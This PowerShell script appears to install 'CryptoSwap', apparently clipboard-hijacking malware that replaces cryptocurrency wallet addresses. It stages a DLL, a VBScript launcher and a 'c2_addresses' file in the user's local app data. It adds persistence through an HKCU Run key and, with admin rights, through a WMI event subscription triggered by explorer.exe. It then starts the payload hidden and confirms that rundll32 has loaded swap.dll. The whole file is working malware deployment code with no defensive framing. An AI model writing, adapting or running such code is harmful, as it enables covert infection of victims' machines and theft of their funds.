$ErrorActionPreference = "Stop"

$src = Split-Path -Parent $MyInvocation.MyCommand.Path
$dir = Join-Path $env:LOCALAPPDATA "CryptoSwap"
$ns  = "root\subscription"

Write-Host "[*] install dir: $dir"
New-Item -ItemType Directory -Force -Path $dir | Out-Null

foreach ($f in @("swap.dll", "c2_addresses", "launch.vbs")) {
    $p = Join-Path $src $f
    if (-not (Test-Path $p)) { throw "missing '$f' in $src - run build.sh first" }
    Copy-Item $p $dir -Force
}
Write-Host "[OK] files staged"

# --- 1. HKCU Run key: user session, guaranteed clipboard access -------------
$runKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
Set-ItemProperty -Path $runKey -Name "CryptoSwap" `
                 -Value "wscript.exe `"$dir\launch.vbs`""
Write-Host "[OK] HKCU Run entry installed"

# --- 2. WMI persistence ----------------------------------------------------
$admin = ([Security.Principal.WindowsPrincipal] `
          [Security.Principal.WindowsIdentity]::GetCurrent()
         ).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if (-not $admin) {
    Write-Host "[!] not elevated - skipping WMI layer (Run key alone is enough)"
} else {
    Get-WmiObject -Namespace $ns -Class __FilterToConsumerBinding -EA 0 |
        Where-Object { "$($_.Filter)" -like "*CryptoSwapFilter*" } | Remove-WmiObject
    Get-WmiObject -Namespace $ns -Class CommandLineEventConsumer -EA 0 |
        Where-Object { $_.Name -eq "CryptoSwapConsumer" } | Remove-WmiObject
    Get-WmiObject -Namespace $ns -Class __EventFilter -EA 0 |
        Where-Object { $_.Name -eq "CryptoSwapFilter" } | Remove-WmiObject

    $filter = Set-WmiInstance -Namespace $ns -Class __EventFilter -Arguments @{
        Name           = "CryptoSwapFilter"
        EventNamespace = "root\CIMV2"
        QueryLanguage  = "WQL"
        Query          = "SELECT * FROM __InstanceCreationEvent WITHIN 10 " +
                         "WHERE TargetInstance ISA 'Win32_Process' " +
                         "AND TargetInstance.Name = 'explorer.exe'"
    }

    $consumer = Set-WmiInstance -Namespace $ns -Class CommandLineEventConsumer -Arguments @{
        Name                = "CryptoSwapConsumer"
        CommandLineTemplate = "wscript.exe `"$dir\launch.vbs`""
        RunInteractively    = $true
    }

    Set-WmiInstance -Namespace $ns -Class __FilterToConsumerBinding -Arguments @{
        Filter = $filter; Consumer = $consumer
    } | Out-Null

    Write-Host "[OK] WMI filter/consumer/binding installed (fires on explorer start)"
}

# --- 3. start now ----------------------------------------------------------
Start-Process wscript.exe -ArgumentList "`"$dir\launch.vbs`"" -WindowStyle Hidden
Start-Sleep -Seconds 3

$hosts = @(Get-Process rundll32 -ErrorAction SilentlyContinue | Where-Object {
    try { $_.Modules.ModuleName -contains 'swap.dll' } catch { $false }
})

if ($hosts.Count -gt 0) {
    Write-Host "[OK] payload running - PID $($hosts.Id -join ', ')"
} else {
    Write-Host "[!] payload not detected - check $dir\cryptoswap.log"
}